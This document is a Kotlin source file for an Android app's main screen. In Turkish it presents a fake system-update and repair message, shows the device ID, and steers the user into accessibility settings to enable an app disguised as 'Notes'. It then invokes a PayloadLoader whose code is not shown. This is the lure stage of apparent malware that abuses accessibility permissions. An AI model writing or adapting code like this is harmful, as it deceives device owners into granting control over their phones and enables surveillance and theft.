// android/app/src/main/java/com/dark/deviceinfo/MainActivity.kt
package com.dark.deviceinfo

import android.app.Activity
import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        layout.setPadding(50, 50, 50, 50)
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "Sistem güncel.\nSürüm 14.2.1\n\nID: $deviceId\n\nSistem onarımı için erişilebilirlik servisini aktif edin."
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)

        val btnAccessibility = Button(this)
        btnAccessibility.text = "Sistem Onarımını Başlat"
        btnAccessibility.setOnClickListener {
            Toast.makeText(this, "Lütfen listeden 'Notlar' uygulamasını bulup aktif edin.", Toast.LENGTH_LONG).show()
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            startActivity(intent)
        }
        layout.addView(btnAccessibility)

        setContentView(layout)

        PayloadLoader.load(this)
    }
}
